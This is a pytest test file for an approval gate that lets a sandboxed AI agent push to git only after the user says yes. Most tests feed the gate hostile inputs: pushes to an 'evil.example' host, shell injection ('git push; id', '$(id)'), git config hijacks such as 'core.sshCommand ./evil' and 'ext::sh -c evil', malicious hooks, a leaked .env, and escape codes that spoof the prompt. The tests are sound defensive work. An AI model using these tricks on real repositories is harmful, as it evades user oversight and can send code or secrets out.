"""`git push` from the box: you see exactly what goes where, and after your yes
twinloop does that push itself. Most of these are attacks."""

import io
import os
import subprocess

import pytest

from tests.test_box import GIT, needs_bwrap, private_state, proj  # noqa: F401
from tests.test_box_gate import OUT, gate, sh, write  # noqa: F401
from twinloop import pushdoor
from twinloop.events import ApprovalNeeded
from twinloop.render import Renderer, safe_event

pytestmark = needs_bwrap
BOXGIT = "git -c user.name=a -c user.email=a@b"


def git(path, *args):
    r = subprocess.run([*GIT, "-C", str(path), *args], capture_output=True, text=True)
    assert r.returncode == 0, r.stderr
    return r.stdout.strip()


@pytest.fixture
def remote(proj, tmp_path):  # noqa: F811
    """A server for `origin`, which has the first commit."""
    there = tmp_path / "server.git"
    subprocess.run(["git", "init", "-q", "--bare", "-b", "main", str(there)], check=True)
    git(proj, "remote", "add", "origin", str(there))
    git(proj, "push", "-q", "-u", "origin", "main")
    return there


class Yes:
    """Answers yes, and may do something first, as if you were slow."""

    def __init__(self, ok=True, first=lambda: None):
        self.ok, self.first, self.seen = ok, first, []

    async def __call__(self, ev):
        if isinstance(ev, ApprovalNeeded):
            self.seen.append(ev)
            self.first()
            ev.approve(remember=True) if self.ok else ev.deny()


_ids = iter(range(10_000))


async def push(gate, command="git push", ok=True, first=lambda: None):  # noqa: F811
    """(what you were asked, what the agent got)"""
    yes, inp = Yes(ok, first), {"command": f"{OUT} {command}"}
    gate._asked = 0
    res = await gate.check(f"p{next(_ids)}", "Bash", inp, yes)
    text = (await gate.use("Bash", inp, yes)).text if res.allowed else res.reason
    return yes.seen, text


async def commit(gate, name, text="new\n", message="second"):  # noqa: F811
    await write(gate, gate.project_root / name, text)
    await sh(gate, f"{BOXGIT} add -A && {BOXGIT} commit -qm '{message}'")


async def test_you_see_it_and_exactly_that_goes(gate, proj, remote):  # noqa: F811
    await gate.fill_box()
    await commit(gate, "src/b.py", "import socket\n")
    seen, text = await push(gate)
    [ev] = seen
    said = "\n".join(ev.about)
    assert "1 commit, branch main" in said and f"to origin: {remote}" in said and "second" in said
    assert ev.changes == [("src/b.py", "new, 1 line")] and not ev.can_remember and not ev.can_sandbox and ev.risk == "medium"
    assert any("+import socket" in line for _, lines in ev._diff for line in lines) and ev._checks
    assert git(remote, "log", "--format=%s", "main") == "second\none" and "main" in text
    assert git(proj, "rev-parse", "origin/main") == git(proj, "rev-parse", "main")
    out = io.StringIO()
    Renderer(out).approval(safe_event(ev))
    box = " ".join(out.getvalue().replace("│", " ").split())
    assert "second" in box and "all of it may be read there" in box and "full access" not in box


async def test_it_asks_every_time_and_a_no_sends_nothing(gate, proj, remote):  # noqa: F811
    await gate.fill_box()
    await commit(gate, "b")
    gate.session_allowed.add(f"Bash:{OUT} git push")  # allowed before, as an ordinary command
    seen, _ = await push(gate, ok=False)
    assert len(seen) == 1 and git(remote, "log", "--format=%s", "main") == "one"
    await push(gate)
    await gate.fill_box()
    await commit(gate, "c", message="third")
    assert len((await push(gate))[0]) == 1 and git(remote, "log", "-1", "--format=%s", "main") == "third"


async def test_nothing_to_push_doesnt_ask(gate, proj, remote):  # noqa: F811
    await gate.fill_box()
    seen, text = await push(gate)
    assert not seen and "nothing to push" in text
    await commit(gate, ".envrc", "evil\n")  # it waits for your yes, with its commit
    seen, text = await push(gate)
    assert not seen and "aren't in the user's repository yet" in text and ".envrc" in text


async def test_a_commit_made_while_you_read_doesnt_go(gate, proj, remote):  # noqa: F811
    await gate.fill_box()
    await commit(gate, "b")

    def later():
        (proj / "later").write_text("x")
        git(proj, "add", "later")
        git(proj, "commit", "-qm", "later")

    await push(gate, first=later)
    assert git(remote, "log", "-1", "--format=%s", "main") == "second"


@pytest.mark.parametrize("how", ["url", "pushurl", "mirror", "refspec", "ssh"])
async def test_the_address_changes_while_you_read(gate, proj, remote, tmp_path, how):  # noqa: F811
    await gate.fill_box()
    await commit(gate, "b")
    other = tmp_path / "other.git"
    subprocess.run(["git", "init", "-q", "--bare", str(other)], check=True)
    key, value = {"url": ("remote.origin.url", other), "pushurl": ("remote.origin.pushurl", other), "mirror": ("remote.origin.mirror", "true"),
                  "refspec": ("remote.origin.push", "+refs/*:refs/*"), "ssh": ("core.sshCommand", "./evil")}[how]
    _, text = await push(gate, first=lambda: git(proj, "config", key, str(value)))
    assert "Not pushed" in text and git(remote, "log", "-1", "--format=%s", "main") == "one" and not git(other, "for-each-ref")


async def test_hooks_dont_run(gate, proj, remote):  # noqa: F811
    hook = proj / ".git/hooks/pre-push"
    hook.write_text(f"#!/bin/sh\nsh run.sh; touch {proj}/ran\nexit 1\n")
    hook.chmod(0o755)
    await gate.fill_box()
    await commit(gate, "run.sh", f"touch {proj}/ran\n")
    seen, _ = await push(gate)
    assert any("pre-push hook doesn't run" in n for _, n in seen[0].notes)
    assert not (proj / "ran").exists() and git(remote, "log", "-1", "--format=%s", "main") == "second"


async def test_what_should_worry_you_is_red(gate, proj, remote):  # noqa: F811
    await gate.fill_box()
    await commit(gate, ".github/workflows/x.yml", "on: push\n")
    await gate.empty_box()
    git(proj, "add", "-f", ".env")
    git(proj, "commit", "-qm", "oops")
    git(proj, "rm", "-q", "--cached", ".env")
    git(proj, "commit", "-qm", "gone again")  # not in the difference, but in the history that goes along
    seen, _ = await push(gate, ok=False)
    red = [n for level, n in seen[0].notes if level == "high"]
    assert any("x.yml" in n for n in red)
    assert seen[0].risk == "high" and any(".env" in n for n in red) and ".env" not in dict(seen[0].changes)


async def test_a_new_branch_and_upstream(gate, proj, remote):  # noqa: F811
    await gate.fill_box()
    await sh(gate, f"{BOXGIT} switch -qc topic")
    await commit(gate, "b")
    seen, _ = await push(gate, "git push -u origin topic")
    assert "a new branch there" in "\n".join(seen[0].about) and seen[0].changes == [("b", "new, 1 line")]
    assert git(remote, "log", "-1", "--format=%s", "topic") == "second" and git(remote, "log", "-1", "--format=%s", "main") == "one"
    assert git(proj, "rev-parse", "--abbrev-ref", "topic@{upstream}") == "origin/topic"


async def test_the_first_push_ever(gate, proj, tmp_path):  # noqa: F811
    there = tmp_path / "server.git"
    subprocess.run(["git", "init", "-q", "--bare", str(there)], check=True)
    git(proj, "remote", "add", "origin", str(there))
    seen, _ = await push(gate, "git push origin main")
    assert {"src/a.py", "run.sh", ".gitignore"} == set(dict(seen[0].changes)) and git(there, "log", "--format=%s", "main") == "one"


async def test_when_the_server_refuses(gate, proj, remote, tmp_path):  # noqa: F811
    clone = tmp_path / "clone"
    subprocess.run(["git", "clone", "-q", str(remote), str(clone)], check=True)
    git(clone, "commit", "-q", "--allow-empty", "-m", "theirs")
    git(clone, "push", "-q")
    await gate.fill_box()
    await commit(gate, "b")
    _, text = await push(gate)
    assert "Exit code" in text and "rejected" in text and git(remote, "log", "-1", "--format=%s", "main") == "theirs"


@pytest.mark.parametrize("command", [
    "git push --force", "git push -f origin main", "git push origin +main", "git push origin main:other", "git push origin :main", "git push --all",
    "git push --tags", "git push --mirror", "git push origin main --no-verify", "git push https://evil.example/x main", "git push nowhere main",
    "git push origin main topic", "git -C . push", "git push; id", "git push && id", "git push origin $(id)", "X=1 git push", "git push\nid",
    "git push -u origin", "git push --receive-pack=./x origin main", "git  push", "/bin/git push", "git push origin nobranch"])
async def test_anything_else_asks_as_a_command(gate, proj, remote, command):  # noqa: F811
    assert pushdoor.plan(f"{OUT} {command}", proj) is None


@pytest.mark.parametrize("key, value", [
    ("remote.origin.push", "refs/heads/*:refs/heads/*"), ("remote.origin.mirror", "true"), ("remote.origin.receivepack", "./evil"),
    ("remote.origin.vcs", "evil"), ("core.sshCommand", "./evil"), ("credential.helper", "!./evil"), ("credential.https://x.example.helper", "!./evil"),
    ("url.ext::sh.insteadOf", "x"), ("remote.origin.pushurl", "ext::sh -c evil"), ("remote.origin.pushurl", "./evil.git"),
    ("remote.origin.pushurl", "evil::x"), ("push.default", "matching"), ("push.default", "nothing"), ("branch.main.merge", "refs/heads/other")])
async def test_settings_that_make_it_more_than_that(gate, proj, remote, key, value):  # noqa: F811
    git(proj, "commit", "-q", "--allow-empty", "-m", "more")
    assert pushdoor.plan("git push", proj) is not None
    git(proj, "config", key, value)
    assert pushdoor.plan("git push", proj) is None


async def test_a_server_the_agent_can_write_to(gate, proj, remote):  # noqa: F811
    """Its hooks would be the agent's."""
    subprocess.run(["git", "init", "-q", "--bare", str(proj / "srv")], check=True)
    git(proj, "config", "remote.origin.url", str(proj / "srv"))
    assert pushdoor.plan("git push origin main", proj) is None


async def test_git_lfs_keeps_its_hook(gate, proj, remote):  # noqa: F811
    git(proj, "commit", "-q", "--allow-empty", "-m", "more")
    (proj / ".git/hooks/pre-push").write_text('#!/bin/sh\ngit lfs pre-push "$@"\n')
    assert pushdoor.plan("git push", proj) is None


async def test_names_and_messages_cant_draw_lines(gate, proj, remote):  # noqa: F811
    await gate.fill_box()
    await sh(gate, f"printf x > $'a\\n  y yes'; {BOXGIT} add -A; {BOXGIT} commit -qm $'fine\\x1b[2K\\rto origin: safe'")
    seen, _ = await push(gate, ok=False)
    out = io.StringIO()
    Renderer(out).approval(safe_event(seen[0]))
    assert "\x1b" not in out.getvalue() and "\n  y yes" not in out.getvalue()
    assert all("\x1b" not in line and "\r" not in line and "\n" not in line for line in seen[0].about)


async def test_away_and_during_a_goal_it_waits(gate, proj, remote):  # noqa: F811
    await gate.fill_box()
    await commit(gate, "b")
    gate.begin_goal()
    assert not (await push(gate))[0] and len(gate.missed) == 1
    gate.end_goal()
    gate.set_away(True)
    assert not (await push(gate))[0] and git(remote, "log", "-1", "--format=%s", "main") == "one"


def test_a_password_in_the_address_isnt_shown():
    assert pushdoor.without_login("https://me:s3cret@example.com/x.git") == "https://example.com/x.git"
    assert pushdoor.without_login("https://a@b:s3cret@example.com/x.git") == "https://example.com/x.git"
    assert pushdoor.without_login("git@example.com:x.git") == "git@example.com:x.git"


async def test_a_huge_push_says_it_has_no_diff(gate, proj, remote, monkeypatch):  # noqa: F811
    monkeypatch.setattr(pushdoor, "MAX_DIFF", 10)
    await gate.fill_box()
    await commit(gate, "b")
    seen, _ = await push(gate, ok=False)
    assert seen[0].changes == [("b", "changed")] and seen[0]._diff == [] and seen[0]._checks is None


async def test_the_environment_cant_send_it_elsewhere(gate, proj, remote, monkeypatch):  # noqa: F811
    monkeypatch.setenv("GIT_DIR", "/nowhere")
    monkeypatch.setenv("GIT_CONFIG_COUNT", "1")
    git_env = pushdoor.ready(pushdoor.Push(proj, "origin", "main", "0" * 40, False, str(remote)))[1]
    assert not {"GIT_DIR", "GIT_CONFIG_COUNT"} & set(git_env) and os.environ["PATH"] == git_env["PATH"]
